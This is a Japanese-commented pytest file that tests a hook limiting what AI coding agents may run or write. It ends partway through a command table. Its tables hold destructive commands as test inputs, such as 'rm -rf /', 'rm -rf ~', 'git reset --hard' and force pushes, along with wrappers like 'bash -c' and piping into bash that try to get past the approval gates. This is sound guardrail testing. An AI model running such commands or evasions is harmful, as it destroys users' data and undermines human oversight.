# Hook（enforce_scope.py・policy.yaml）の規則ごとの「止める入力・通す入力」の表。
#
# 各規則を、規則のid（policy.yamlのid）と対にして固定する。
# 入力の多くは、runs/hook_log.jsonl・会話記録で実際に起きた誤検知・見逃しを、案件に依らない形に写したもの。
# 何も起きないのが正常な規則（通す側）が多いため、止める側（必ず反応する入力）を先に並べる（CLAUDE.md）。
#
# 実ワークスペースを使わない。Hook一式を一時ディレクトリの架空のプロジェクトへ複写して実行する（test_enforce_scope.pyと同じ）。
# 環境変数 HOOK_RULES_SOURCE_DIR に別の版の .claude/hooks を指定すると、その版に当てられる（直す前の版で落ちることの確認用）。
import atexit
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import warnings

import pytest
import yaml

REAL_ROOT = pathlib.Path(__file__).resolve().parents[2]
SOURCE = pathlib.Path(os.environ.get("HOOK_RULES_SOURCE_DIR") or REAL_ROOT / ".claude" / "hooks")

ROOT = pathlib.Path(tempfile.mkdtemp(prefix="hook_rules_table_project_")).resolve()
atexit.register(shutil.rmtree, ROOT, ignore_errors=True)
HOOK = ROOT / ".claude" / "hooks" / "enforce_scope.py"
POLICY = ROOT / ".claude" / "hooks" / "policy.yaml"


PROJECT_STATE = (
    '案件名: "架空の案件"\n'
    '現フェーズ: "要件定義"\n'
    'フェーズ状態: "着手前"\n'
    '次の一手: "確認する"\n'
    '最終更新: "2026-01-01"\n'
    'フェーズ一覧:\n'
    '  - "要件定義"\n'
    '  - "基本設計"\n'
)
STATE_PATH = str(ROOT / "project_state.yml")


def _build_project() -> None:
    """架空のプロジェクト（ROOT）に、Hook 一式の複製と、設定・台帳を置く。収集の時点で1回、複製が消えていたときに作り直す。"""
    shutil.copytree(SOURCE, ROOT / ".claude" / "hooks", ignore=shutil.ignore_patterns("__pycache__", "*.bak"), dirs_exist_ok=True)
    (ROOT / "project_scope.yaml").write_text(
        yaml.safe_dump({"product_code_paths": ["src/app/**"], "test_code_paths": ["src/tests/**"],
                        # 外部通信の許可の宛先（宛先×誰が）。ticket-manager と main だけが allowed.example へ、誰でも any.example へ
                        "network_allow": [{"host": "allowed.example", "agents": ["ticket-manager", "main"]},
                                          {"host": "any.example", "agents": ["*"]}]}), encoding="utf-8")
    # 工程の状態（STA-01 は、現フェーズ・フェーズ状態の値が変わる編集だけを確認にする）
    (ROOT / "project_state.yml").write_text(PROJECT_STATE, encoding="utf-8", newline="")
    (ROOT / "ledger" / "tasks").mkdir(parents=True, exist_ok=True)
    (ROOT / "ledger" / "tasks" / "DEV-T-01.yaml").write_text(
        yaml.safe_dump({"id": "DEV-T-01", "allowed_scope": ["src/app/**"], "protected_paths": []}), encoding="utf-8")
    (ROOT / "ledger" / "tasks" / "DEV-T-02.yaml").write_text(
        yaml.safe_dump({"id": "DEV-T-02", "allowed_scope": [], "protected_paths": []}), encoding="utf-8")
    # どこでも書けるTask。仕組み自身の保護が、Taskの範囲に依らず効くことを確かめる（範囲の外で拒否されるのと区別する）
    (ROOT / "ledger" / "tasks" / "DEV-T-03.yaml").write_text(
        yaml.safe_dump({"id": "DEV-T-03", "allowed_scope": ["**"], "protected_paths": []}), encoding="utf-8")
    (ROOT / "ledger" / "tasks" / "TST-T-01.yaml").write_text(
        yaml.safe_dump({"id": "TST-T-01", "allowed_scope": ["src/tests/a/**"], "protected_paths": ["src/tests/a/old.py"]}),
        encoding="utf-8")


_build_project()
_LOG_DIR = tempfile.mkdtemp(prefix="hook_rules_table_logs_")
atexit.register(shutil.rmtree, _LOG_DIR, ignore_errors=True)

SCRATCH = "/c/Users/u/AppData/Local/Temp/claude/p/scratchpad"
WIN_TEMP = "C:\\Users\\u\\AppData\\Local\\Temp\\tmp.0w"


def run_hook(tool: str, agent: str | None, tool_input: dict, env_extra: dict | None = None,
             env_drop: tuple[str, ...] = (), cwd: str | None = None) -> tuple[str | None, str]:
    """cwd は、Hook の入力の作業場所（シェルの書き込み先の相対パスの基準）。省略時はリポジトリ直下。"""
    env = dict(os.environ, CLAUDE_PROJECT_DIR=str(ROOT), ENFORCE_SCOPE_LOG_DIR=_LOG_DIR)
    for key in ("LEDGER_HEADLESS", "LEDGER_TASK_ID", "LEDGER_BLIND_WORKER", "LEDGER_WORK_DIR", "LEDGER_EXEC_ID") + tuple(env_drop):
        env.pop(key, None)
    env.update(env_extra or {})
    payload = {"tool_name": tool, "agent_type": agent, "tool_input": tool_input, "cwd": cwd or str(ROOT)}
    if not (HOOK.is_file() and POLICY.is_file()):
        # 全件の最中に複製が消えた（QC-27）。止まらずに作り直し、警告に残す（警告は pytest の最後の要約に出る）
        warnings.warn(f"Hook の複製が消えていたので作り直した：{ROOT}", stacklevel=2)
        _build_project()
    proc = subprocess.run([sys.executable, str(HOOK)], input=json.dumps(payload).encode("utf-8"),
                          capture_output=True, env=env)
    # 何も出力しない＝通す、と読むため、Hook が動かなかった場合（スクリプトが開けない・異常終了）を「通す」と取り違えない
    assert proc.returncode == 0, f"Hook が異常終了しました（終了コード {proc.returncode}）：{proc.stderr.decode('utf-8', errors='replace')[-400:]}"
    out = proc.stdout.decode("utf-8", errors="replace").strip()
    if not out:
        return None, ""
    spec = json.loads(out)["hookSpecificOutput"]
    return spec["permissionDecision"], spec.get("permissionDecisionReason", "")


def expect(decision: str | None, expected: str) -> bool:
    return decision in (None, "allow") if expected == "pass" else decision == expected


HEADLESS = {"LEDGER_HEADLESS": "1"}
# 表のサブエージェントの行は、どこでも書ける Task（DEV-T-03）で流す。範囲を持つサブエージェントのシェルの書き込みは
# Task の範囲で判定する（SCW-*）ため、Task が無いと、確かめたい規則より先に範囲の判定で止まる。範囲の判定は SCW の表で確かめる
ANY_SCOPE_TASK = {"LEDGER_TASK_ID": "DEV-T-03"}


def table_env(agent: str | None, headless: bool) -> dict | None:
    env = dict(HEADLESS) if headless else {}
    if agent:
        env.update(ANY_SCOPE_TASK)
    return env or None

# (規則のid, ツール, エージェント, コマンド, 期待, ヘッドレスか)
BASH_TABLE = [
    # --- 1-1 危険の判定を、承認より先に行う（連結しても確認に格下げされない） ---
    ("DNG-02", "Bash", None, "python tools/ledger.py cancel T-1 --by S --reason x; git reset --hard", "deny", False),
    ("DNG-01", "Bash", None, "python tools/ledger.py plan-gate F-1 --approve --by S && git push --force origin main", "deny", False),
    # --- 作業ツリーの破壊的リセット：git と reset の間・reset の後ろのオプションの位置に左右されない（P6） ---
    ("DNG-02", "Bash", None, "git reset --hard HEAD", "deny", False),
    ("DNG-02", "Bash", None, "git reset -q --hard HEAD", "deny", False),
    ("DNG-02", "Bash", None, "git reset HEAD~1 --hard", "deny", False),
    ("DNG-02", "Bash", None, "git -C src reset --hard HEAD", "deny", False),
    ("DNG-02", "Bash", None, 'git -C "D:/dev/x y" reset -q --hard HEAD', "deny", False),
    ("DNG-02", "Bash", None, "git -C=src reset --hard", "deny", False),
    ("DNG-02", "Bash", None, "git --no-pager -c core.quotepath=false reset --hard", "deny", False),
    ("DNG-02", "Bash", None, f'R="{SCRATCH}/rehearsal"; git -C "$R" reset -q --hard HEAD', "deny", False),   # 一時の置き場所でも拒否（今までと同じ）
    ("DNG-02", "PowerShell", None, "git -C src reset -q --hard HEAD", "deny", False),
    ("DNG-02", "Bash", "dev-worker", "git -C src reset -q --hard HEAD", "deny", True),
    ("DNG-02", "Bash", None, "git reset --soft HEAD~1", "pass", False),
    ("DNG-02", "Bash", None, "git reset -q HEAD -- src/a.py", "pass", False),
    ("DNG-02", "Bash", None, "git reset -q HEAD; echo --hard", "pass", False),          # 別の文の --hard
    ("DNG-02", "Bash", None, "git -C src log --oneline -3", "pass", False),
    ("DNG-02", "Bash", None, 'git commit -m "git -C x reset -q --hard を止める"', "pass", False),
    # --- 1-2 承認：区切った部分の先頭で判定する（実際の打ち方は必ず確認になる） ---
    ("APR-01", "Bash", None, 'cd "E:/dev/x" && python tools/ledger.py plan-gate F-1 --approve --by S', "ask", False),
    ("APR-04", "Bash", None, "export PYTHONUTF8=1; timeout 590 python tools/ledger.py run-adversary F-1 --since --override --by S --reason x", "ask", False),
    ("APR-02", "Bash", None, ".venv/Scripts/python.exe tools/ledger.py human-gate F-1 --approve --by S", "ask", False),
    ("APR-05", "PowerShell", None, "python tools\\ledger.py cancel T-1 --by S --reason x", "ask", False),
    ("APR-05", "Bash", None, 'bash -c "python tools/ledger.py cancel T-1 --by S --reason x"', "ask", False),
    ("APR-01", "Bash", None, 'echo "python tools/ledger.py plan-gate F-1 --approve --by S" | bash', "ask", False),
    ("APR-03", "Bash", None, "for f in a b; do python tools/ledger.py legacy $f --accept --by S --reason x; done", "ask", False),
    ("APR-06", "Bash", None, "python tools/ledger.py cycle DEV-1-01 --override --by S --reason x", "ask", False),
    ("APR-06", "PowerShell", None, "python tools\\ledger.py cycle DEV-1-01 --override --by S --reason x", "ask", False),
    ("APR-06", "Bash", None, "python tools/ledger.py cycle DEV-1-01 --dry-run", "pass", False),          # 止め時を超える判断を含まない
    ("APR-06", "Bash", None, "python tools/ledger.py cycle DEV-1-01 --retry", "pass", False),
    ("APR-07", "Bash", None, "python tools/ledger.py loop FUNC-1 --until 18:00 --max-cost 20 --by S", "ask", False),
    ("APR-07", "PowerShell", None, "python tools\\ledger.py loop FUNC-1 --until 18:00 --max-cost 20 --by S", "ask", False),
    ("APR-07", "Bash", None, "python tools/ledger.py loop FUNC-1 --dry-run", "pass", False),              # 確かめるだけは上限を決めない
    # --- 確かめるだけのコマンドに、判断の引数を付けた呼び出しは拒否（理由は AI に届く。settings.json の確認より先に効く） ---
    ("OPT-01", "Bash", None, "python tools/ledger.py loop FUNC-1 --until 18:00 --max-cost 20 --by S --dry-run", "deny", False),
    ("OPT-01", "PowerShell", None, "python tools\\ledger.py loop FUNC-1 --dry-run --max-cost 20", "deny", False),
    ("OPT-01", "Bash", None, "export PYTHONIOENCODING=utf-8 && python tools/ledger.py loop FUNC-1 --max-cost 30 --dry-run; echo \"exit=$?\"", "deny", False),
    ("OPT-01", "Bash", None, "python tools/ledger.py loop FUNC-1 --dry-run --until 18:00", "pass", False),   # 確認に当たらない引数は止めない
    ("OPT-01", "Bash", None, "python tools/ledger.py loop --help --dry-run --max-cost 1", "pass", False),
    ("OPT-01", "Bash", None, "python tools/ledger.py cycle DEV-1-01 --dry-run --max-cost 1", "pass", False),  # loop だけ
    ("OPT-01", "Bash", None, 'git commit -m "loop --dry-run --max-cost を拒否する"', "pass", False),
    # 1-2 実行されない文字列には当てない
    ("APR-05", "Bash", None, 'git commit -m "ledger.py cancel の説明"', "pass", False),
    ("APR-04", "Bash", None, 'git commit -m "件名" -m "python tools/ledger.py run-adversary F-1 --override を足す"', "pass", False),
    ("APR-05", "Bash", None, "git commit -F - <<'EOF'\npython tools/ledger.py cancel T-1 --by S --reason x\nEOF", "pass", False),
    ("APR-05", "Bash", None, "git commit -m \"$(cat <<'EOF'\n件名\n\npython tools/ledger.py cancel T-1 --by S --reason x\nEOF\n)\"", "pass", False),
    ("APR-05", "Bash", None, "python tools/ledger.py cancel --help", "pass", False),
    ("APR-05", "Bash", None, "grep -n cancel tools/ledger.py", "pass", False),
    ("RW-01", "Bash", None, "cat > docs/x.md.tmp <<'EOF'\npython tools/ledger.py cancel T-1\nEOF", "deny", False),   # 本文の承認には当てず、書き換えの拒否になる（2-1）
    ("DEL-02", "Bash", None, 'git commit -m "fix: rm -rf src の誤検知を直す"', "pass", False),
    ("RW-03", "Bash", None, 'git commit -m "sed -i をやめて Edit にする"', "pass", False),
    # --- 1-4 再帰削除：対象のパスで判定する ---
    ("DEL-01", "Bash", None, "rm -rf /", "deny", False),
    ("DEL-01", "Bash", None, "rm -rf ~", "deny", False),
    ("DEL-01", "Bash", None, "rm -rf .git", "deny", False),
    ("DEL-01", "Bash", None, "rm -rf ..", "deny", False),
    ("DEL-01", "Bash", None, 'powershell -NoProfile -Command "Remove-Item -Recurse -Force C:\\"', "deny", False),
    ("DEL-01", "Bash", None, 'bash -c "rm -rf /"', "deny", False),
    ("DEL-02", "Bash", None, "rm -rf ../_baseline_wt", "ask", False),       # 親ディレクトリの下：全員denyではなく、確認
    ("DEL-02", "Bash", None, "rm -rf /tmp/../src", "ask", False),            # `..`で一時の置き場所を抜けるものは、一時の置き場所とみなさない
    ("DEL-02", "Bash", None, 'powershell -NoProfile -Command "Remove-Item -Recurse -Force src"', "ask", False),
    ("DEL-01", "Bash", None, "rm -rf / # allowed_scope", "deny", False),
    ("DEL-01", "Bash", None, "rm -rf .", "deny", False),
    ("DEL-01", "PowerShell", None, "Remove-Item -Recurse -Force C:\\", "deny", False),
    ("DEL-01", "Bash", "dev-worker", "rm -rf /", "deny", True),
    ("DEL-02", "Bash", None, "rm -rf src", "ask", False),
    ("DEL-02", "Bash", None, "rm -r -f src/frontend/node_modules", "ask", False),
    ("DEL-02", "Bash", None, f"S={SCRATCH}; rm -rf src", "ask", False),
    ("DEL-02", "PowerShell", None, "Remove-Item -r -fo src", "ask", False),
    ("DEL-02", "PowerShell", None, "cmd /c rd /s /q src", "ask", False),
    ("DEL-02", "PowerShell", None, "foreach($n in 'a','b'){ Remove-Item $n -Recurse -Force }", "ask", False),
    ("DEL-02", "Bash", "dev-worker", "rm -rf src/app/build", "deny", True),
    ("DEL-02", "Bash", "tester", 'rm -rf "E:/dev/x/src/frontend/node_modules"', "deny", True),
    ("DEL-02", "Bash", "dev-worker", "rm -rf src/app/build", "deny", False),
    ("DEL-02", "Bash", None, "rm -rf /tmp/x", "pass", False),
    ("DEL-02", "Bash", None, "rm -fr /tmp/x", "pass", False),
    ("DEL-02", "Bash", None, f'S="{SCRATCH}"; rm -rf "$S/proj"; mkdir -p "$S/proj"', "pass", False),
    ("DEL-02", "Bash", None, 'rm -rf "$(cygpath -m /tmp)/rtest"', "pass", False),
    ("DEL-02", "PowerShell", None, f'Remove-Item "{WIN_TEMP}" -Recurse -Force -Confirm:$false', "pass", False),
    ("DEL-02", "PowerShell", None, "Remove-Item $env:TEMP\\x -Recurse -Force -ErrorAction SilentlyContinue", "pass", False),
    ("DEL-02", "Bash", "dev-worker", "cd src/app && rm -rf build", "deny", True),
    ("DEL-02", "Bash", "dev-worker", "rm -rf eslint-test", "deny", True),                # cd していない相対パスはリポジトリの中
    ("DEL-02", "Bash", "dev-worker", "cd /tmp && rm -rf eslint-test && mkdir eslint-test", "pass", True),   # cd した先を基準に読む
    ("DEL-02", "Bash", "dev-worker", "rm -rf /tmp/eslint-test/node_modules", "pass", True),
    ("DEL-02", "Bash", "tester", "T=$(cygpath -m /tmp)/rtest; rm -rf $T; mkdir -p $T", "pass", True),
    ("DEL-02", "Bash", None, "cd src/backend && rm -rf .mypy_cache && mypy .", "pass", False),   # 作り直せるキャッシュ
    ("DEL-02", "Bash", None, "rm -rf src/frontend/.next", "pass", False),
    ("DEL-02", "Bash", None, "rm -f src/app/x.pyc", "pass", False),           # 再帰でない削除は対象外
    ("DEL-02", "Bash", None, "docker rm -f container_name", "pass", False),
    ("DEL-02", "Bash", None, "git rm -r --cached src/app", "pass", False),
    # --- 1-3 書き換え：一時の置き場所かは、書き込み先のパスで判定する ---
    ("RW-03", "Bash", None, f"S={SCRATCH}; sed -i s/a/b/ docs/a.md", "deny", False),   # 2-1 で ask から deny
    ("RW-03", "Bash", None, "sed -i 's/a/b/' docs/a.md  # /tmp/", "deny", False),
    ("RW-02", "Bash", None, "python - <<'E'\np=input()\nopen(p,'w').write('x')\nE", "ask", False),
    # 書き込み先の分からないスクリプトの書き込みは、別の部分が一時の置き場所へ書いていても確認になる
    # （P2 で、代入した文字列の書き込み先は読むようにしたため、読めない形 Path(input()) にした）
    ("RW-02", "Bash", None, "python - <<'E'\nimport pathlib\np=pathlib.Path(input())\np.write_text('x')\nE\nsed 's/a/b/' a.yaml > \"$TMP/b.yaml\"", "ask", False),
    # 規則が複数当たって確認になるとき（拒否にならない書き込み先：読めない・リポジトリの外）、理由には、先に当たった規則を示す
    ("RW-02", "Bash", None, "python - <<'E'\nopen(p,'w').write('x')\nE\necho x > Q:/elsewhere/a.txt", "ask", False),
    ("RW-01", "Bash", None, f"cat > docs/a.md <<'E'\nx\nE\nls {SCRATCH}", "deny", False),
    ("RW-05", "PowerShell", None, f"$sp=\"{WIN_TEMP}\"; Set-Content -Path docs/a.md -Value x", "deny", False),
    ("RW-03", "Bash", None, f"S=\"{SCRATCH}\"; sed -i 's/a/b/' \"$S/x.md\"", "pass", False),
    ("RW-01", "Bash", None, f"S=\"{SCRATCH}\"; cat > \"$S/a.md\" <<'E'\nx\nE", "pass", False),
    ("RW-05", "PowerShell", None, "Set-Content -Path $env:TEMP\\a.txt -Value x", "pass", False),
    ("RW-04", "Bash", None, "echo x > /tmp/out.txt", "pass", False),
]


@pytest.mark.parametrize("rule_id, tool, agent, command, expected, headless", BASH_TABLE,
                         ids=[f"{row[0]}:{row[4]}:{i}" for i, row in enumerate(BASH_TABLE)])
def test_command_rules(rule_id, tool, agent, command, expected, headless):
    decision, reason = run_hook(tool, agent, {"command": command}, table_env(agent, headless))
    assert expect(decision, expected), f"{rule_id}: {command!r} -> {decision}（{reason}）"
    if expected in ("deny", "ask") and rule_id.startswith(("DNG", "DEL", "APR", "RW", "OPT")):
        assert f"[{rule_id}]" in reason, reason   # 理由に規則のidが出る（ログから規則を引けるように）


# (規則, エージェント, 書き込み先, タスク, 期待)
WRITE_TABLE = [
    ("PROT", "skeleton-builder", ".claude/hooks/policy.yaml", None, "deny"),
    ("PROT", "skeleton-builder", ".claude/settings.json", None, "deny"),
    ("PROT", "dev-worker", "tools/ledger.py", "DEV-T-03", "deny"),
    ("PROT", "tester", "project_scope.yaml", "DEV-T-03", "deny"),
    ("PROT", "dev-worker", ".claude/hooks/policy.yaml", "DEV-T-03", "deny"),
    ("STATIC", "skeleton-builder", "docs/x.md", None, "deny"),
    ("EMPTY", "dev-worker", "src/app/a.py", "DEV-T-02", "deny"),
    ("STATIC", "skeleton-builder", "skeleton/src/index.html", None, "allow"),
    ("STATIC", "skeleton-builder", "skeleton/README.md", None, "allow"),
    ("EMPTY", "dev-worker", "src/app/a.py", "DEV-T-01", "allow"),
    ("PROT", "dev-worker", "src/app/a.py", "DEV-T-03", "allow"),   # 同じTaskで、保護されないパスには書ける
]


@pytest.mark.parametrize("rule, agent, rel, task, expected", WRITE_TABLE,
                         ids=[f"{row[0]}:{row[1]}:{row[2]}" for row in WRITE_TABLE])
def test_write_rules(rule, agent, rel, task, expected):
    env = {"LEDGER_TASK_ID": task} if task else None
    decision, reason = run_hook("Write", agent, {"file_path": str(ROOT / rel), "content": "x"}, env)
    assert decision == expected, f"{rule}: {agent} -> {rel}: {decision}（{reason}）"


# --- BL-08：書ける範囲を持つサブエージェントの、シェル・スクリプトの書き込みは、Write・Edit と同じ範囲で判定する ---
# Task：DEV-T-01（src/app/**）、TST-T-01（src/tests/a/**、保護 src/tests/a/old.py）。product_code_paths は src/app/**。
# 作業場所（cwd）は、リポジトリ直下からの相対で書く（None は直下）。止める側を先に並べる。
_WORK = {"LEDGER_WORK_DIR": str(ROOT / "runs" / "work" / "E-1"), "LEDGER_EXEC_ID": "E-1"}
# (規則, ツール, エージェント, コマンド, Task, 作業場所, 追加の環境変数, 期待)
SCW_TABLE = [
    ("SCW-01", "Bash", "tester", "printf x > src/app/x.py", "TST-T-01", None, None, "deny"),        # BL-08 の確かめ方（製品コード）
    ("SCW-01", "Bash", "dev-worker", "printf x > src/other/x.py", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "Bash", "dev-worker", "cat > src/other/x.py <<'E'\nx\nE", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "Bash", "dev-worker", "python - <<'E'\nopen('src/other/x.py','w').write('x')\nE", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "Bash", "dev-worker", "python - <<'E'\np='src/other/x.py'\ns=open(p).read()\nopen(p,'w').write(s)\nE", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "Bash", "dev-worker", "cp src/app/a.py src/other/a.py", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "Bash", "dev-worker", "sed -i s/a/b/ src/other/a.py", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "PowerShell", "dev-worker", "Set-Content -Path src/other/a.py -Value x", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "Bash", "tester", "sed -i s/a/b/ src/tests/a/old.py", "TST-T-01", None, None, "deny"),   # protected_paths
    ("SCW-01", "Bash", "dev-worker", "echo x > src/app/a.py", None, None, None, "deny"),                  # Task が無い
    ("SCW-01", "Bash", "dev-worker", "echo x > src/app/a.py", "DEV-T-02", None, None, "deny"),            # 範囲が空
    ("SCW-01", "Bash", "skeleton-builder", "echo x > skeleton/plan/a.md", None, None, None, "deny"),
    ("SCW-01", "Bash", "skeleton-builder", "echo x > docs/a.md", None, None, None, "deny"),
    ("SCW-01", "Bash", "dev-worker", "echo x > other/a.py", "DEV-T-01", "src", None, "deny"),             # 作業場所 src を基準に src/other
    ("SCW-01", "Bash", "dev-worker", "cd src && echo x > other/a.py", "DEV-T-01", None, None, "deny"),
    ("SCW-01", "Bash", "dev-worker", "cd .. && echo x > other/a.py", "DEV-T-01", "src/app", None, "deny"),
    ("SCW-02", "Bash", "dev-worker", "echo x > /c/Users/u/notes.txt", "DEV-T-01", None, None, "deny"),
    ("SCW-03", "Bash", "dev-worker", "echo x > $OUT", "DEV-T-01", None, None, "deny"),
    ("SCW-03", "Bash", "dev-worker", "python - <<'E'\nimport os\np=os.environ['X']+'/a.py'\nopen(p,'w').write('x')\nE", "DEV-T-01", None, None, "deny"),
    # --- 通す ---
    ("SCW-01", "Bash", "dev-worker", "cat > src/app/a.py <<'E'\nx\nE", "DEV-T-01", None, None, "pass"),
    ("SCW-01", "Bash", "dev-worker", "cat > a.py <<'E'\nx\nE", "DEV-T-01", "src/app", None, "pass"),       # 作業場所を基準に範囲の中
    ("SCW-01", "Bash", "dev-worker", "cd src/app && python - <<'E'\np='a.py'\nopen(p,'w').write('x')\nE", "DEV-T-01", None, None, "pass"),
    ("SCW-01", "Bash", "dev-worker", "sed -i s/a/b/ src/app/a.py && git add src/app/a.py", "DEV-T-01", None, None, "pass"),
    ("SCW-01", "Bash", "tester", "printf x > src/tests/a/new.py", "TST-T-01", None, None, "pass"),
    ("SCW-01", "Bash", "dev-worker", "cat > runs/reports/DEV-T-01.yaml <<'E'\nx\nE", "DEV-T-01", None, None, "pass"),   # 完了報告
    ("SCW-01", "Bash", "tester", "echo x > runs/work/E-1/sens.py", "TST-T-01", None, _WORK, "pass"),   # 実行ごとの置き場所
    ("SCW-01", "Bash", "dev-worker", "echo x > runs/work/E-1/sens.py", "DEV-T-01", None, _WORK, "deny"),   # dev-worker は書けない
    ("SCW-02", "Bash", "dev-worker", f"echo x > {SCRATCH}/a.txt", "DEV-T-01", None, None, "pass"),     # 一時の置き場所
    ("SCW-02", "Bash", "dev-worker", "cd /tmp && echo x > a.txt", "DEV-T-01", None, None, "pass"),
    ("SCW-03", "Bash", "dev-worker", "python -m pytest -q > /dev/null 2>&1; cat src/other/a.py", "DEV-T-01", None, None, "pass"),
    ("SCW-01", "Bash", "general-purpose", "echo x > src/other/a.py", None, None, None, "pass"),         # 範囲を持たないエージェントは対象外
]


@pytest.mark.parametrize("rule_id, tool, agent, command, task, cwd, extra, expected", SCW_TABLE,
                         ids=[f"{row[0]}:{row[7]}:{i}" for i, row in enumerate(SCW_TABLE)])
def test_scoped_shell_writes(rule_id, tool, agent, command, task, cwd, extra, expected):
    env = {**HEADLESS, **(extra or {})}
    if task:
        env["LEDGER_TASK_ID"] = task
    decision, reason = run_hook(tool, agent, {"command": command}, env, cwd=str(ROOT / cwd) if cwd else None)
    assert expect(decision, expected), f"{rule_id}: {command!r} -> {decision}（{reason}）"
    if expected == "deny":
        assert f"[{rule_id}]" in reason, reason


@pytest.mark.parametrize("cwd, command, expected", [
    (None, "echo x > a.txt", "deny"),                  # 直下を基準に、リポジトリの中
    (SCRATCH, "echo x > a.txt", "pass"),               # 作業場所（一時の置き場所）を基準に読む
    (SCRATCH, "echo x > ../../../../../x.txt", "ask"),  # 作業場所から外へ出た（一時の置き場所でない）
])
def test_main_session_rewrite_reads_relative_targets_from_the_input_cwd(cwd, command, expected):
    decision, reason = run_hook("Bash", None, {"command": command}, cwd=cwd)
    assert expect(decision, expected), f"{command!r} -> {decision}（{reason}）"


# --- 2-4 NotebookEdit も、Write・Edit と同じ判定に掛ける（書き込み先は notebook_path） ---
NOTEBOOK_TABLE = [
    ("general-purpose", "docs/a.ipynb", None, "deny"),            # 定義の無いAgentは読み取り専用
    ("investigator", "docs/a.ipynb", None, "deny"),               # 読み取り専用のAgent
    ("skeleton-builder", ".claude/hooks/x.ipynb", None, "deny"),  # 仕組み自身
    ("dev-worker", "src/other/a.ipynb", "DEV-T-01", "deny"),      # Taskの範囲の外
    ("dev-worker", "src/app/a.ipynb", "DEV-T-01", "allow"),
    ("skeleton-builder", "skeleton/src/a.ipynb", None, "allow"),
]


@pytest.mark.parametrize("agent, rel, task, expected", NOTEBOOK_TABLE, ids=[f"{r[0]}:{r[1]}" for r in NOTEBOOK_TABLE])
def test_notebook_edit_is_judged_like_write(agent, rel, task, expected):
    env = {"LEDGER_TASK_ID": task} if task else None
    decision, reason = run_hook("NotebookEdit", agent, {"notebook_path": str(ROOT / rel), "new_source": "x"}, env)
    assert decision == expected, f"{agent} -> {rel}: {decision}（{reason}）"


def test_notebook_edit_is_in_the_hook_matchers():
    settings = json.loads((REAL_ROOT / ".claude" / "settings.json").read_text(encoding="utf-8"))
    matchers = [entry["matcher"].split("|") for entry in settings["hooks"]["PreToolUse"]]
    assert all("NotebookEdit" in m for m in matchers if "Write" in m), matchers


def test_every_guard_hook_blocks_the_action_when_it_cannot_run():
    # 守りの Hook が起動できない（python が PATH に無い等）・異常終了・時間切れのとき、指定が無いと操作はそのまま進み、守りが黙って外れる
    settings = json.loads((REAL_ROOT / ".claude" / "settings.json").read_text(encoding="utf-8"))
    hooks = [hook for entry in settings["hooks"]["PreToolUse"] for hook in entry["hooks"]]
    assert len(hooks) >= 2
    loose = [hook["command"] for hook in hooks if hook.get("onFailure") != "block" or not hook.get("timeout")]
    assert not loose, f"onFailure: block か timeout の無い PreToolUse の Hook: {loose}"


@pytest.mark.parametrize("path", ["skeleton/plan/x.md", str(ROOT / "skeleton" / "plan" / "x.ipynb")])
def test_protect_skeleton_plan_denies_relative_and_notebook_paths(path):
    key = "notebook_path" if path.endswith(".ipynb") else "file_path"
    payload = {"tool_name": "NotebookEdit" if key == "notebook_path" else "Write", "agent_type": "skeleton-builder",
               "tool_input": {key: path}, "cwd": str(ROOT)}
    env = dict(os.environ, CLAUDE_PROJECT_DIR=str(ROOT), ENFORCE_SCOPE_LOG_DIR=_LOG_DIR)
    proc = subprocess.run([sys.executable, str(ROOT / ".claude" / "hooks" / "protect_skeleton_plan.py")],
                          input=json.dumps(payload).encode(), capture_output=True, env=env)
    out = proc.stdout.decode().strip()
    assert out and json.loads(out)["hookSpecificOutput"]["permissionDecision"] == "deny", \
        (path, proc.returncode, proc.stderr.decode("utf-8", errors="replace")[-400:])


# --- 1-8 内部エラー：メインセッションのBash・PowerShellは確認にする（Read・Write等は今までどおり通す） ---
@pytest.fixture()
def broken_policy():
    original = POLICY.read_text(encoding="utf-8")
    POLICY.write_text("{ this is : not valid yaml :::", encoding="utf-8")
    try:
        yield
    finally:
        POLICY.write_text(original, encoding="utf-8")


@pytest.mark.parametrize("tool", ["Bash", "PowerShell"])
def test_main_session_shell_is_asked_when_the_hook_is_broken(broken_policy, tool):
    # Write等が今までどおり通ることは、test_enforce_scope.py の test_main_session_still_allowed_when_policy_yaml_is_broken
    decision, reason = run_hook(tool, None, {"command": "git status"})
    assert decision == "ask" and "内部エラー" in reason, reason


# --- 1-2 テストを見ないWorker：パイプで実行系へ渡すechoの文は、除かずに判定する ---
BLIND = {"LEDGER_HEADLESS": "1", "LEDGER_BLIND_WORKER": "1", "LEDGER_TASK_ID": "DEV-T-01"}


@pytest.mark.parametrize("command, expected", [
    ('echo "pytest -q" | bash', "deny"),          # 文が実行される
    ('echo "python -m pytest" | sh', "deny"),
    ('bash -c "pytest -q"', "deny"),
    ('echo "pytest -q を流さない" > /tmp/note.txt', "pass"),   # 文はデータ（ファイルへ書くだけ）
    ("printf '%s %s' 'a' 'pytest は実行しない'", "pass"),      # 引用符の引数が複数でも、すべて文として除く
    ('git commit -m "pytest の結果を直す"', "pass"),
])
def test_a_blind_worker_echo_piped_to_a_shell_is_judged(command, expected):
    decision, reason = run_hook("Bash", "dev-worker", {"command": command}, BLIND)
    assert expect(decision, expected), f"{command!r} -> {decision}（{reason}）"


# ============ 残りの規則 ============
REPO_FILE = str(ROOT / "docs" / "a.md")

STAGE2_COMMANDS = [
    # --- 2-2 git：リモートを壊すものは全員 deny ---
    ("DNG-01", "Bash", None, "git -C . push --force origin main", "deny", False),
    ("DNG-01", "Bash", None, "git push origin +main", "deny", False),
    ("DNG-01", "Bash", None, "git push origin :main", "deny", False),
    ("DNG-01", "Bash", None, "git push --delete origin feature/x", "deny", False),
    ("DNG-01", "Bash", None, "git push --mirror backup", "deny", False),
    ("DNG-01", "Bash", "dev-worker", "git push origin +main", "deny", True),
    # 2-2 git：未コミットの変更・枝を失うものは、メインは ask・サブエージェントは deny
    ("GIT-01", "Bash", None, "git checkout -- .", "ask", False),
    ("GIT-01", "Bash", None, "git checkout HEAD~1 -- src/app/a.py", "ask", False),
    ("GIT-02", "Bash", None, "git restore src/app/a.py", "ask", False),
    ("GIT-03", "Bash", None, "git stash drop", "ask", False),
    ("GIT-03", "Bash", None, "git stash clear", "ask", False),
